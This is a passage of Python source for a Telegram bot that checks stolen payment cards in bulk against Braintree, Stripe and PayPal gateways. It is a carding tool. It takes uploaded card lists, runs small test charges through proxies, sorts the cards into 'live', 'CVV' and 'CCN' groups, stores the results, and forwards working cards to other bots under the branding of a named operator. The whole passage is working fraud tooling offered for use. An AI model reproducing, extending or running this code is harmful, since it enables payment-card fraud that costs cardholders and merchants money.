                info_parts.append(card_type)
            if category_type != 'Unknown' and category_type != card_type:
                info_parts.append(category_type)

            card_info_display = ' • '.join(info_parts) if info_parts else 'BIN data not available'
            country_display = f"{country} {country_flag}" if country != 'Unknown' else 'N/A'

            display_message = message
            result_type = card_info.get('result', '')

            # Fix display for Success (Braintree Approved)
            if status == 'Success' or result_type == 'Success':
                display_status_approved = 'Approved ✅'
                display_message_approved = 'Charged 5$ Successfully!'
            else:
                display_status_approved = None
                display_message_approved = None

            # Get gateway name
            gateway_name = full_result.get('gateway', 'UNKNOWN').upper()

            # Fix display for CVV and CCN cards (show full details)
            if result_type == 'cvv' or 'insufficient funds' in message.lower():
                display_status = 'CVV ✅'
                display_message = 'Insufficient Funds ✅'
                card_info_display = ' — '.join(info_parts) if info_parts else 'N/A'
                country_display = f"{country} {country_flag}" if country != 'Unknown' else f'Unknown {country_flag}'

                formatted_msg = f"""<b>♛════════════════════════════════════════════════♛</b>
        <b>⚜️     F  A  T  H  I     A  Z  Z  A  M     ⚜️</b>
<b>♛════════════════════════════════════════════════♛</b>
<b>💳  CARD     ::</b> <code>{card_info.get('card', 'N/A')}</code>
<b>🏦  BANK     ::</b> {bank_display} — {card_info_display}
<b>🌍  COUNTRY  ::</b> {country_display}
<b>⚙️  GATEWAY  ::</b> {gateway_name}
<b>🕒  RUNTIME  ::</b> {runtime_display}
<b>✅  STATUS   ::</b> {display_status}
<b>⚡️  RESPONSE ::</b> {display_message}
<b>♛════════════════════════════════════════════════♛</b>
        <b>👑   D E S I G N E D   &   P O W E R E D   B Y   👑</b>
                <b>✦  F  A  T  H  I     A  Z  Z  A  M  ✦</b>
<b>♛════════════════════════════════════════════════♛</b>"""
            elif result_type == 'ccn' or 'security code' in message.lower() or 'security number' in message.lower():
                display_status = 'CCN ✅'
                display_message = 'CVV Mismatch ✅'
                card_info_display = ' — '.join(info_parts) if info_parts else 'N/A'
                country_display = f"{country} {country_flag}" if country != 'Unknown' else f'Unknown {country_flag}'

                formatted_msg = f"""<b>♛════════════════════════════════════════════════♛</b>
        <b>⚜️     F  A  T  H  I     A  Z  Z  A  M     ⚜️</b>
<b>♛════════════════════════════════════════════════♛</b>
<b>💳  CARD     ::</b> <code>{card_info.get('card', 'N/A')}</code>
<b>🏦  BANK     ::</b> {bank_display} — {card_info_display}
<b>🌍  COUNTRY  ::</b> {country_display}
<b>⚙️  GATEWAY  ::</b> {gateway_name}
<b>🕒  RUNTIME  ::</b> {runtime_display}
<b>✅  STATUS   ::</b> {display_status}
<b>⚡️  RESPONSE ::</b> {display_message}
<b>♛════════════════════════════════════════════════♛</b>
        <b>👑   D E S I G N E D   &   P O W E R E D   B Y   👑</b>
                <b>✦  F  A  T  H  I     A  Z  Z  A  M  ✦</b>
<b>♛════════════════════════════════════════════════♛</b>"""
            else:
                # Full message for Approved cards
                card_info_display = ' — '.join(info_parts) if info_parts else 'N/A'
                country_display = f"{country} {country_flag}" if country != 'Unknown' else f'Unknown {country_flag}'

                if display_status_approved:
                    formatted_msg = f"""<b>♛════════════════════════════════════════════════♛</b>
        <b>⚜️     F  A  T  H  I     A  Z  Z  A  M     ⚜️</b>
<b>♛════════════════════════════════════════════════♛</b>
<b>💳  CARD     ::</b> <code>{card_info.get('card', 'N/A')}</code>
<b>🏦  BANK     ::</b> {bank_display} — {card_info_display}
<b>🌍  COUNTRY  ::</b> {country_display}
<b>⚙️  GATEWAY  ::</b> {gateway_name}
<b>🕒  RUNTIME  ::</b> {runtime_display}
<b>✅  STATUS   ::</b> {display_status_approved}
<b>⚡️  RESPONSE ::</b> {display_message_approved}
<b>♛════════════════════════════════════════════════♛</b>
        <b>👑   D E S I G N E D   &   P O W E R E D   B Y   👑</b>
                <b>✦  F  A  T  H  I     A  Z  Z  A  M  ✦</b>
<b>♛════════════════════════════════════════════════♛</b>"""
                else:
                    formatted_msg = f"""<b>♛════════════════════════════════════════════════♛</b>
        <b>⚜️     F  A  T  H  I     A  Z  Z  A  M     ⚜️</b>
<b>♛════════════════════════════════════════════════♛</b>
<b>💳  CARD     ::</b> <code>{card_info.get('card', 'N/A')}</code>
<b>🏦  BANK     ::</b> {bank_display} — {card_info_display}
<b>🌍  COUNTRY  ::</b> {country_display}
<b>⚙️  GATEWAY  ::</b> {gateway_name}
<b>🕒  RUNTIME  ::</b> {runtime_display}
<b>✅  STATUS   ::</b> {status} {status_emoji}
<b>⚡️  RESPONSE ::</b> {display_message}
<b>♛════════════════════════════════════════════════♛</b>
        <b>👑   D E S I G N E D   &   P O W E R E D   B Y   👑</b>
                <b>✦  F  A  T  H  I     A  Z  Z  A  M  ✦</b>
<b>♛════════════════════════════════════════════════♛</b>"""

        await update.message.reply_text(formatted_msg, parse_mode='HTML')


async def send_cards_auto(update: Update, card_details, gateway_code):
    """Send cards automatically after bulk processing completes"""
    country_flags = {
        'US': '🇺🇸', 'UK': '🇬🇧', 'CA': '🇨🇦', 'AU': '🇦🇺', 'DE': '🇩🇪', 'FR': '🇫🇷',
        'IT': '🇮🇹', 'ES': '🇪🇸', 'BR': '🇧🇷', 'MX': '🇲🇽', 'IN': '🇮🇳', 'CN': '🇨🇳',
        'JP': '🇯🇵', 'KR': '🇰🇷', 'RU': '🇷🇺', 'SA': '🇸🇦', 'AE': '🇦🇪', 'EG': '🇪🇬',
        'ZA': '🇿🇦', 'NG': '🇳🇬', 'AR': '🇦🇷', 'CL': '🇨🇱', 'CO': '🇨🇴', 'PE': '🇵🇪',
        'NL': '🇳🇱', 'BE': '🇧🇪', 'CH': '🇨🇭', 'AT': '🇦🇹', 'SE': '🇸🇪', 'NO': '🇳🇴',
        'DK': '🇩🇰', 'FI': '🇫🇮', 'PL': '🇵🇱', 'TR': '🇹🇷', 'GR': '🇬🇷', 'PT': '🇵🇹',
        'IE': '🇮🇪', 'NZ': '🇳🇿', 'SG': '🇸🇬', 'MY': '🇲🇾', 'TH': '🇹🇭', 'VN': '🇻🇳',
        'PH': '🇵🇭', 'ID': '🇮🇩', 'PK': '🇵🇰', 'BD': '🇧🇩', 'IL': '🇮🇱', 'QA': '🇶🇦',
        'KW': '🇰🇼', 'OM': '🇴🇲', 'BH': '🇧🇭', 'JO': '🇯🇴', 'LB': '🇱🇧', 'MA': '🇲🇦',
        'TN': '🇹🇳', 'DZ': '🇩🇿', 'KE': '🇰🇪', 'GH': '🇬🇭', 'UG': '🇺🇬', 'TZ': '🇹🇿'
    }

    categories = [
        ('approved', '✅ Approved'),
        ('live', '💳 LIVE')
    ]

    for category_key, category_name in categories:
        cards = card_details.get(category_key, [])
        if not cards:
            continue

        # Limit to 5 cards to avoid Telegram's 4096 character limit
        max_display = 5
        combined_msg = f"╔══════════════════════════╗\n"
        combined_msg += f"  {category_name} - {len(cards)} cards\n"
        combined_msg += f"╚══════════════════════════╝\n\n"

        for idx, card_info in enumerate(cards[:max_display], 1):
            if isinstance(card_info, dict):
                full_result = card_info.get('full_result', {})

                if full_result:
                    bin_info = full_result.get('bin_info', {})
                    status = full_result.get('status', 'Unknown')
                    message = full_result.get('message', 'N/A')

                    country = bin_info.get('country', 'Unknown')
                    country_code = bin_info.get('country_code', '')
                    brand = bin_info.get('brand', 'Unknown')
                    card_type = bin_info.get('type', 'Unknown')
                    category_type = bin_info.get('category', 'Unknown')
                    bank = bin_info.get('bank', 'Unknown')

                    country_flag = country_flags.get(country_code, '🌍')
                    status_emoji = "✅" if status in ["Approved", "Live"] else "❌"

                    if gateway_code == 'stripe_auth':
                        bank_display = bank if bank != 'Unknown' else 'N/A'

                        info_parts = []
                        if brand != 'Unknown':
                            info_parts.append(brand.upper())
                        if card_type != 'Unknown':
                            info_parts.append(card_type.upper())
                        if category_type != 'Unknown' and category_type != card_type:
                            info_parts.append(category_type.title())

                        card_info_display = ' • '.join(info_parts) if info_parts else 'BIN data not available'
                        country_display = f"{country.upper()} {country_flag}" if country != 'Unknown' else 'N/A'

                        message_lower = message.lower()

                        if 'challenge' in message_lower:
                            display_status = '𝗢𝗧𝗣 ✅'
                            display_response = 'Challenge Required !❌ !❌'
                        elif 'attempted' in message_lower:
                            display_status = 'attempted ✅'
                            display_response = 'PASSED'
                        elif 'succeeded' in message_lower:
                            display_status = 'succeeded ✅'
                            display_response = 'PASSED'
                        else:
                            display_status = f"{status} {status_emoji}"
                            display_response = message

                        combined_msg += f"""━━━━━━━━━━━━━━━━━━━━━━
🔑 • 𝗖𝗮𝗿𝗱 ⇾ {card_info.get('card', 'N/A')}
📡 • 𝗦𝘁𝗮𝘁𝘂𝘀 ⇾ {display_status}
💬 • 𝗥𝗲𝘀𝗽𝗼𝗻𝘀𝗲 ⇾ {display_response}
━━━━━━━━━━━━━━━━━━━━━━
🏦 • 𝗜𝘀𝘀𝘂𝗲𝗿 ⇾ {bank_display}
💳 • 𝗜𝗻𝗳𝗼 ⇾ {card_info_display}
🌍 • 𝗖𝗼𝘂𝗻𝘁𝗿𝘆 ⇾ {country_display}
━━━━━━━━━━━━━━━━━━━━━━
⚡️ • 𝗚𝗮𝘁𝗲𝘄𝗮𝘆 ⇾ STRIPE AUTH
━━━━━━━━━━━━━━━━━━━━━━\n\n"""
                    else:
                        bank_display = bank if bank != 'Unknown' else 'N/A'

                        info_parts = []
                        if brand != 'Unknown':
                            info_parts.append(brand)
                        if card_type != 'Unknown':
                            info_parts.append(card_type)
                        if category_type != 'Unknown' and category_type != card_type:
                            info_parts.append(category_type)

                        card_info_display = ' • '.join(info_parts) if info_parts else 'BIN data not available'
                        country_display = f"{country} {country_flag}" if country != 'Unknown' else 'N/A'

                        display_message = message
                        result_type = card_info.get('result', '')

                        # Fix display for Success (Braintree Approved)
                        if status == 'Success' or result_type == 'Success':
                            display_status_final = 'Approved ✅'
                            display_message_final = 'Charged 5$ Successfully!'
                        elif status == 'Live' or result_type in ['cvv', 'ccn', 'LIVE']:
                            display_status_final = f"{status} {status_emoji}"
                            if result_type == 'cvv' or 'insufficient funds' in message.lower():
                                display_message_final = 'Insufficient Funds ✅'
                            elif result_type == 'ccn' or 'security code' in message.lower() or 'security number' in message.lower():
                                display_message_final = 'CVV Mismatch ✅'
                            elif result_type == 'LIVE':
                                display_message_final = 'Card Live ✅'
                            else:
                                display_message_final = display_message
                        else:
                            display_status_final = f"{status} {status_emoji}"
                            display_message_final = display_message

                        combined_msg += f"""━━━━━━━━━━━━━━━━━━━━━━
🔑 • 𝗖𝗮𝗿𝗱 ⇾ {card_info.get('card', 'N/A')}
📡 • 𝗦𝘁𝗮𝘁𝘂𝘀 ⇾ {display_status_final}
💬 • 𝗥𝗲𝘀𝗽𝗼𝗻𝘀𝗲 ⇾ {display_message_final}
━━━━━━━━━━━━━━━━━━━━━━
🏦 • 𝗜𝘀𝘀𝘂𝗲𝗿 ⇾ {bank_display}
💳 • 𝗜𝗻𝗳𝗼 ⇾ {card_info_display}
🌍 • 𝗖𝗼𝘂𝗻𝘁𝗿𝘆 ⇾ {country_display}
━━━━━━━━━━━━━━━━━━━━━━
⚡️ • 𝗚𝗮𝘁𝗲𝘄𝗮𝘆 ⇾ {full_result.get('gateway', 'UNKNOWN').upper()}
━━━━━━━━━━━━━━━━━━━━━━\n\n"""
                else:
                    card_text = card_info.get('card', 'N/A')
                    result_text = card_info.get('result', 'Unknown')
                    result_emoji = '✅' if result_text in ['Success', 'LIVE'] else '❌'
                    combined_msg += f"`{idx}.` `{card_text}` {result_emoji} **{result_text}**\n"

        if len(cards) > max_display:
            combined_msg += f"\n➕ And {len(cards) - max_display} more cards"

        await update.message.reply_text(combined_msg, parse_mode='Markdown')


async def process_bulk_cards(update: Update, valid_cards, status_msg, gateway_code='braintree'):
    """
    Background task for processing bulk cards without blocking the bot
    """
    user_id = update.effective_user.id

    print(f"📊 [DEBUG] Starting process_bulk_cards with {len(valid_cards) if valid_cards else 0} cards")

    gateway = registry.get(gateway_code)
    if not gateway:
        print(f"❌ Invalid gateway: {gateway_code}, using braintree as fallback")
        gateway = registry.get('braintree')
        gateway_code = 'braintree'

    # Check if valid_cards is empty
    if not valid_cards or len(valid_cards) == 0:
        print(f"❌ [DEBUG] No valid cards found! valid_cards = {valid_cards}")
        await status_msg.edit_text(
            "❌ **No valid cards found!**\n\n"
            "Please upload a file with valid cards.",
            parse_mode='Markdown'
        )
        return

    print(f"✅ [DEBUG] Cards validation passed. Processing {len(valid_cards)} cards...")

    try:
        # Determine concurrent mode based on gateway
        concurrent_threads = 3 if gateway_code == 'braintree' else 1
        mode_text = f"Concurrent ({concurrent_threads} threads)" if concurrent_threads > 1 else "Sequential (1 at a time)"

        await status_msg.edit_text(
            f"╔═══════════════════════════╗\n"
            f"║   🚀 **PROCESSING STARTED**   ║\n"
            f"╚═══════════════════════════╝\n\n"
            f"📊 Total Cards: `{len(valid_cards)}`\n"
            f"🔄 Mode: **{mode_text}**\n"
            f"⏳ Status: **Processing...**\n\n"
            f"━━━━━━━━━━━━━━━━━━━━━━━━━",
            parse_mode='Markdown'
        )

        results = {'approved': 0, 'cvv': 0, 'ccn': 0, 'declined': 0, 'postal_code': 0, 'error': 0, 'live': 0}

        card_details = {
            'approved': [],
            'cvv': [],
            'ccn': [],
            'declined': [],
            'postal_code': [],
            'error': [],
            'live': []
        }

        import time
        start_time = time.time()
        processed_count = 0

        # Braintree: 3 concurrent threads, Stripe Auth: 1 thread
        concurrent_threads = 3 if gateway_code == 'braintree' else 1
        semaphore = asyncio.Semaphore(concurrent_threads)
        lock = asyncio.Lock()

        session_id = f"{user_id}_{int(start_time)}"
        BULK_RESULTS_CACHE[session_id] = card_details

        async def process_single_card(card, card_number):
            nonlocal processed_count
            try:
                async with semaphore:
                    user_id = update.effective_user.id

                    if STOP_FLAGS.get(user_id, False):
                        print(f"🛑 Stop requested by user {user_id}, halting process")
                        return

                    try:
                        parts = card.split('|')
                        cc_number = parts[0].strip()
                        exp_month = parts[1].strip()
                        exp_year = parts[2].strip()
                        cvv = parts[3].strip()

                        # Track time for this card
                        card_start_time = time.time()

                        # Track active check
                        await increment_active_checks(user_id)

                        try:
                            check_result = await gateway.check_card(cc_number, exp_month, exp_year, cvv, str(user_id))
                        finally:
                            # Always decrement even if check fails
                            await decrement_active_checks(user_id)

                        # Calculate elapsed time for this card
                        card_elapsed_time = time.time() - card_start_time

                        # Save result to database for ALL gateways and ALL users
                        await save_gateway_result(check_result, cc_number, exp_month, exp_year, cvv, user_id)

                        result = check_result.get('status', 'Unknown')

                        if result == 'Approved':
                            result = 'Success'
                        elif result == 'Live':
                            result = 'LIVE'
                        elif result in ['CVV Error', 'CVV']:
                            result = 'cvv'
                        elif result == 'CCN':
                            result = 'ccn'
                        elif result == 'Postal Code Error':
                            result = 'PostalCode'
                        elif result in ['Declined', 'Dead']:
                            result = 'Failure'

                        await asyncio.to_thread(increment_user_checks, user_id)

                        card_full = f"{cc_number}|{exp_month}|{exp_year}|{cvv}"

                        card_info = {
                            'card': card_full,
                            'result': result,
                            'full_result': check_result,
                            'gateway_code': gateway_code,
                            'elapsed_time': card_elapsed_time
                        }

                        if user_id in CURRENT_FILE_PATH:
                            await remove_card_from_file_safe(CURRENT_FILE_PATH[user_id], card, user_id)

                        async with lock:
                            if result == 'Success':
                                results['approved'] += 1
                                card_details['approved'].append(card_info)
                            elif result == 'LIVE':
                                results['live'] += 1
                                card_details['live'].append(card_info)
                            elif result == 'cvv':
                                results['cvv'] += 1
                                card_details['cvv'].append(card_info)
                            elif result == 'ccn':
                                results['ccn'] += 1
                                card_details['ccn'].append(card_info)
                            elif result == 'PostalCode':
                                results['postal_code'] += 1
                                card_details['postal_code'].append(card_info)
                            elif result in ['Failure', 'Dead']:
                                results['declined'] += 1
                                card_details['declined'].append(card_info)
                            else:
                                results['error'] += 1
                                card_details['error'].append(card_info)

                            processed_count += 1

                            # Update progress bar for every single card (real-time)
                            if True:
                                # Safety check to prevent division by zero
                                total_cards = len(valid_cards) if valid_cards else 1
                                percentage = int((processed_count / total_cards) * 100) if total_cards > 0 else 0
                                filled = int(percentage / 5)
                                bar = "█" * filled + "░" * (20 - filled)

                                elapsed = time.time() - start_time
                                avg_time = elapsed / processed_count if processed_count > 0 else 1
                                remaining = int(
                                    (total_cards - processed_count) * avg_time) if total_cards > processed_count else 0
                                mins, secs = divmod(remaining, 60)

                                cards_per_sec = processed_count / elapsed if elapsed > 0 else 0

                                # Build interactive buttons (live updating)
                                keyboard = []
                                if results['approved'] > 0:
                                    keyboard.append([InlineKeyboardButton(f"✅ Approved ({results['approved']})",
                                                                          callback_data=f"view_{session_id}_approved")])
                                if results['live'] > 0:
                                    keyboard.append([InlineKeyboardButton(f"💳 LIVE ({results['live']})",
                                                                          callback_data=f"view_{session_id}_live")])
                                if results['cvv'] > 0:
                                    keyboard.append([InlineKeyboardButton(f"💳 CVV ({results['cvv']})",
                                                                          callback_data=f"view_{session_id}_cvv")])
                                if results['ccn'] > 0:
                                    keyboard.append([InlineKeyboardButton(f"🔒 CCN ({results['ccn']})",
                                                                          callback_data=f"view_{session_id}_ccn")])
                                if results['declined'] > 0:
                                    keyboard.append([InlineKeyboardButton(f"❌ Declined ({results['declined']})",
                                                                          callback_data=f"view_{session_id}_declined")])
                                if results['postal_code'] > 0:
                                    keyboard.append([InlineKeyboardButton(f"📮 Postal ({results['postal_code']})",
                                                                          callback_data=f"view_{session_id}_postal_code")])
                                if results['error'] > 0 and user_id == ADMIN_ID:
                                    keyboard.append([InlineKeyboardButton(f"⚠️ Errors ({results['error']})",
                                                                          callback_data=f"view_{session_id}_error")])

                                reply_markup = InlineKeyboardMarkup(keyboard) if keyboard else None

                                try:
                                    await status_msg.edit_text(
                                        f"╔═══════════════════════════╗\n"
                                        f"║   🚀 **PROCESSING...**   ║\n"
                                        f"╚═══════════════════════════╝\n\n"
                                        f"📊 Progress: `{processed_count}/{total_cards}` ({percentage}%)\n"
                                        f"{bar}\n\n"
                                        f"✅ Approved: `{results['approved']}`\n"
                                        f"💚 LIVE: `{results['live']}`\n"
                                        f"💳 CVV: `{results['cvv']}`\n"
                                        f"🔒 CCN: `{results['ccn']}`\n"
                                        f"❌ Declined: `{results['declined']}`\n"
                                        f"📮 Postal: `{results['postal_code']}`\n\n"
                                        f"⏱️ Time Left: `{mins}m {secs}s`\n"
                                        f"⚡ Speed: `{cards_per_sec:.1f}` cards/sec\n\n"
                                        f"━━━━━━━━━━━━━━━━━━━━━━━━━\n"
                                        f"👇 **Click buttons to view cards:**",
                                        parse_mode='Markdown',
                                        reply_markup=reply_markup
                                    )
                                except:
                                    pass

                        # Send every card immediately (real-time display)
                        await send_single_card(update, card_info, gateway_code)

                        # Send to approved bot if card is Approved
                        if result == 'Success':
                            await send_to_approved_bot(card_info, user_id)

                        # Send to CVV bot if card is CVV
                        elif result == 'cvv':
                            await send_to_cvv_bot(card_info, user_id)

                    except asyncio.CancelledError:
                        raise
                    except Exception as e:
                        print(f"❌ [ERROR] Card check failed: {str(e)}")
                        async with lock:
                            results['error'] += 1
                            processed_count += 1
            except (asyncio.CancelledError, RuntimeError):
                pass
            except Exception as e:
                print(f"⚠️ Unexpected error in process_single_card: {e}")

        tasks = [process_single_card(card, idx) for idx, card in enumerate(valid_cards, 1)]

        try:
            await asyncio.gather(*tasks, return_exceptions=True)
        except asyncio.CancelledError:
            print("⚠️ Bulk processing cancelled by user")
            for task in tasks:
                if not task.done():
                    task.cancel()
            return
        except Exception as e:
            print(f"⚠️ Error during bulk processing: {e}")

        total_time = int(time.time() - start_time)
        total_time = max(total_time, 1)  # Prevent division by zero
        mins, secs = divmod(total_time, 60)

        total = results['approved'] + results['live'] + results['declined'] + results['postal_code'] + results['error']
        success_rate = int(((results['approved'] + results['live']) / total * 100)) if total > 0 else 0

        keyboard = []
        if results['approved'] > 0:
            keyboard.append([InlineKeyboardButton(f"✅ Approved ({results['approved']})",
                                                  callback_data=f"view_{session_id}_approved")])
        if results['live'] > 0:
            keyboard.append(
                [InlineKeyboardButton(f"💳 LIVE ({results['live']})", callback_data=f"view_{session_id}_live")])
        if results['declined'] > 0:
            keyboard.append([InlineKeyboardButton(f"❌ Declined ({results['declined']})",
                                                  callback_data=f"view_{session_id}_declined")])
        if results['postal_code'] > 0:
            keyboard.append([InlineKeyboardButton(f"📮 Postal Code ({results['postal_code']})",
                                                  callback_data=f"view_{session_id}_postal_code")])
        if results['error'] > 0:
            keyboard.append(
                [InlineKeyboardButton(f"⚠️ Errors ({results['error']})", callback_data=f"view_{session_id}_error")])

        reply_markup = InlineKeyboardMarkup(keyboard) if keyboard else None

        was_stopped = STOP_FLAGS.get(user_id, False)

        # Prepare error line (admin only)
        error_line = f"│ ⚠️ Errors: `{results['error']}`\n" if user_id == ADMIN_ID else ""

        if was_stopped:
            await status_msg.edit_text(
                f"╔═══════════════════════════╗\n"
                f"║  🛑 **PROCESS STOPPED**  🛑  ║\n"
                f"╚═══════════════════════════╝\n\n"
                f"┌─ **PARTIAL STATISTICS** ─┐\n"
                f"│ 📊 Checked: `{processed_count}/{len(valid_cards)}`\n"
                f"│ ✅ Approved: `{results['approved']}`\n"
                f"│ 💳 LIVE: `{results['live']}`\n"
                f"│ ❌ Declined: `{results['declined']}`\n"
                f"│ 📮 Postal Code: `{results['postal_code']}`\n"
                f"{error_line}"
                f"└──────────────────────────┘\n\n"
                f"✅ Checked cards have been removed from file\n"
                f"📂 Remaining cards are still in the file\n\n"
                f"━━━━━━━━━━━━━━━━━━━━━━━━━\n"
                f"👇 **Click buttons below to view cards:**",
                parse_mode='Markdown',
                reply_markup=reply_markup
            )
        else:
            await status_msg.edit_text(
                f"╔═══════════════════════════╗\n"
                f"║  🎉 **CHECK COMPLETED!**  🎉  ║\n"
                f"╚═══════════════════════════╝\n\n"
                f"┌─ **FINAL STATISTICS** ───┐\n"
                f"│ 📊 Total Cards: `{len(valid_cards)}`\n"
                f"│ ✅ Approved: `{results['approved']}`\n"
                f"│ 💳 LIVE: `{results['live']}`\n"
                f"│ ❌ Declined: `{results['declined']}`\n"
                f"│ 📮 Postal Code: `{results['postal_code']}`\n"
                f"{error_line}"
                f"└──────────────────────────┘\n\n"
                f"📈 Success Rate: `{success_rate}%`\n"
                f"⏱️ Total Time: `{mins}m {secs}s`\n"
                f"⚡ Speed: `{(len(valid_cards) / total_time if total_time > 0 else 0):.1f}` cards/sec\n\n"
                f"━━━━━━━━━━━━━━━━━━━━━━━━━\n"
                f"👇 **Click buttons below to view cards:**",
                parse_mode='Markdown',
                reply_markup=reply_markup
            )

    finally:
        if user_id in STOP_FLAGS:
            del STOP_FLAGS[user_id]
        if user_id in CURRENT_FILE_PATH:
            del CURRENT_FILE_PATH[user_id]
        if user_id in FILE_LOCKS:
            del FILE_LOCKS[user_id]
        if user_id in QUEUE_STATUS:
            del QUEUE_STATUS[user_id]
        print(f"🧹 Cleaned up resources for user {user_id}")


@authorized_only
async def handle_document(update: Update, context: ContextTypes.DEFAULT_TYPE):
    """
    Handle uploaded .txt files for bulk card checking
    Shows gateway selection before adding to queue
    """
    document = update.message.document

    if document.mime_type != 'text/plain':
        await update.message.reply_text(
            "❌ Please send a .txt file only!",
            parse_mode='Markdown'
        )
        return

    upload_dir = '/tmp/uploaded_files'
    if not os.path.exists(upload_dir):
        os.makedirs(upload_dir)

    timestamp = datetime.now().strftime('%Y%m%d_%H%M%S')
    user_id = update.effective_user.id
    filename = f"cards_{user_id}_{timestamp}.txt"
    filepath = os.path.join(upload_dir, filename)

    file = await context.bot.get_file(document.file_id)
    await file.download_to_drive(filepath)

    print(f"📥 File saved to server: {filepath}")

    with open(filepath, 'r', encoding='utf-8') as f:
        file_content = f.read()

    cards = file_content.strip().split('\n')

    valid_cards = [card.strip() for card in cards if '|' in card and len(card.split('|')) == 4]

    if not valid_cards:
        await update.message.reply_text(
            "❌ No valid cards found in file!\n\n"
            "Format: `card|month|year|cvv`",
            parse_mode='Markdown'
        )
        return

    CURRENT_FILE_PATH[user_id] = filepath

    status_msg = await update.message.reply_text(
        f"╔═══════════════════════════╗\n"
        f"║   📥 **FILE RECEIVED**   ║\n"
        f"╚═══════════════════════════╝\n\n"
        f"📊 Total Cards: `{len(valid_cards)}`\n\n"
        f"Please select gateway for bulk processing:",
        parse_mode='Markdown'
    )

    PENDING_BULK_FILES[user_id] = {
        'valid_cards': valid_cards,
        'status_msg': status_msg,
        'update': update,
        'filepath': filepath
    }

    # Admin gets both gateways, regular users get Stripe Auth only
    available_gateways = []
    if user_id == ADMIN_ID and registry.get('braintree'):
        available_gateways.append([InlineKeyboardButton("🔵 Braintree 5$", callback_data="bulk_braintree")])
    if registry.get('stripe_auth'):
        available_gateways.append([InlineKeyboardButton("🟣 Stripe Auth", callback_data="bulk_stripe_auth")])
    if registry.get('stripe_charge_1'):
        available_gateways.append([InlineKeyboardButton("💵 Stripe Charge 1$", callback_data="bulk_stripe_charge_1")])
    if registry.get('stripe_charge_new_1'):
        available_gateways.append(
            [InlineKeyboardButton("💳 Stripe Charge New 1$", callback_data="bulk_stripe_charge_new_1")])
    if registry.get('stripe_charge'):
        available_gateways.append([InlineKeyboardButton("💰 Stripe Charge 9$", callback_data="bulk_stripe_charge")])
    if registry.get('stripe_charge_ccn'):
        available_gateways.append([InlineKeyboardButton("🔒 Stripe CCN", callback_data="bulk_stripe_charge_ccn")])
    if registry.get('paypal_cvv'):
        available_gateways.append([InlineKeyboardButton("💙 PayPal CVV 1$", callback_data="bulk_paypal_cvv")])
    if registry.get('paypal_cvv_5'):
        available_gateways.append([InlineKeyboardButton("💚 PayPal CVV 5$", callback_data="bulk_paypal_cvv_5")])
    if registry.get('otp'):
        available_gateways.append([InlineKeyboardButton("🔐 OTP", callback_data="bulk_otp")])

    if not available_gateways:
        await update.message.reply_text(
            "❌ No gateways available! Please contact admin.",
            parse_mode='Markdown'
        )
        return

    keyboard = available_gateways
    reply_markup = InlineKeyboardMarkup(keyboard)

    await status_msg.edit_text(
        f"╔═══════════════════════════╗\n"
        f"║   📥 **FILE RECEIVED**   ║\n"
        f"╚═══════════════════════════╝\n\n"
        f"📊 Total Cards: `{len(valid_cards)}`\n\n"
        f"Please select gateway for bulk processing:",
        reply_markup=reply_markup,
        parse_mode='Markdown'
    )


@authorized_only
async def handle_message(update: Update, context: ContextTypes.DEFAULT_TYPE):
    card_input = update.message.text.strip()
    user_id = update.effective_user.id
    chat_id = update.message.chat_id
    is_group = chat_id < 0  # Negative chat_id means group/supergroup

    if '|' in card_input:
        # Check proxy health before proceeding
        from utils.proxy_checker import check_proxy_health

        proxy_ok, proxy_msg = await check_proxy_health()

        if not proxy_ok:
            warning_msg = (
                "⚠️ *PROXY WARNING* ⚠️\n\n"
                f"{proxy_msg}\n\n"
                "❌ *Card checking is currently unavailable*\n\n"
                "🔧 Please contact admin: `@fathiazzam_proo`\n"
                "⏰ Try again later when proxy is restored."
            )
            await update.message.reply_text(warning_msg, parse_mode='Markdown')
            return

        # Store card with composite key: user_id + chat_id + message_id
        chat_id = update.message.chat_id
        message_id = update.message.message_id
        card_key = f"{user_id}_{chat_id}_{message_id}"
        PENDING_CARDS[card_key] = card_input

        # Admin gets all gateways, regular users get Stripe gateways + OTP
        if user_id == ADMIN_ID:
            keyboard = [
                [
                    InlineKeyboardButton("🔵 Braintree 5$", callback_data=f"gateway_braintree_card_{card_key}"),
                    InlineKeyboardButton("🟣 Stripe Auth", callback_data=f"gateway_stripe_auth_card_{card_key}")
                ],
                [
                    InlineKeyboardButton("💵 Stripe Charge 1$",
                                         callback_data=f"gateway_stripe_charge_1_card_{card_key}"),
                    InlineKeyboardButton("💳 Stripe New 1$",
                                         callback_data=f"gateway_stripe_charge_new_1_card_{card_key}")
                ],
                [
                    InlineKeyboardButton("💰 Stripe Charge 9$", callback_data=f"gateway_stripe_charge_card_{card_key}"),
                    InlineKeyboardButton("🔒 Stripe CCN", callback_data=f"gateway_stripe_charge_ccn_card_{card_key}")
                ],
                [
                    InlineKeyboardButton("💙 PayPal CVV 1$", callback_data=f"gateway_paypal_cvv_card_{card_key}"),
                    InlineKeyboardButton("💚 PayPal CVV 5$", callback_data=f"gateway_paypal_cvv_5_card_{card_key}")
                ],
                [
                    InlineKeyboardButton("🔐 OTP", callback_data=f"gateway_otp_card_{card_key}")
                ]
            ]
            gateway_text = "🔍 **Select Gateway:**\n\n🔵 **Braintree 5$**\n🟣 **Stripe Auth**\n💵 **Stripe Charge 1$**\n💰 **Stripe Charge 9$**\n🔒 **Stripe CCN**\n💙 **PayPal 1$**\n💚 **PayPal 5$**\n🔐 **OTP**\n\n━━━━━━━━━━━━━━━━━━━━━━━━━"
        else:
            keyboard = [
                [
                    InlineKeyboardButton("🟣 Stripe Auth", callback_data=f"gateway_stripe_auth_card_{card_key}"),
                    InlineKeyboardButton("💵 Stripe Charge 1$", callback_data=f"gateway_stripe_charge_1_card_{card_key}")
                ],
                [
                    InlineKeyboardButton("💳 Stripe New 1$",
                                         callback_data=f"gateway_stripe_charge_new_1_card_{card_key}"),
                    InlineKeyboardButton("💰 Stripe Charge 9$", callback_data=f"gateway_stripe_charge_card_{card_key}")
                ],
                [
                    InlineKeyboardButton("🔒 Stripe CCN", callback_data=f"gateway_stripe_charge_ccn_card_{card_key}"),
                    InlineKeyboardButton("💙 PayPal CVV 1$", callback_data=f"gateway_paypal_cvv_card_{card_key}")
                ],
                [
                    InlineKeyboardButton("💚 PayPal CVV 5$", callback_data=f"gateway_paypal_cvv_5_card_{card_key}"),
                    InlineKeyboardButton("🔐 OTP", callback_data=f"gateway_otp_card_{card_key}")
                ]
            ]
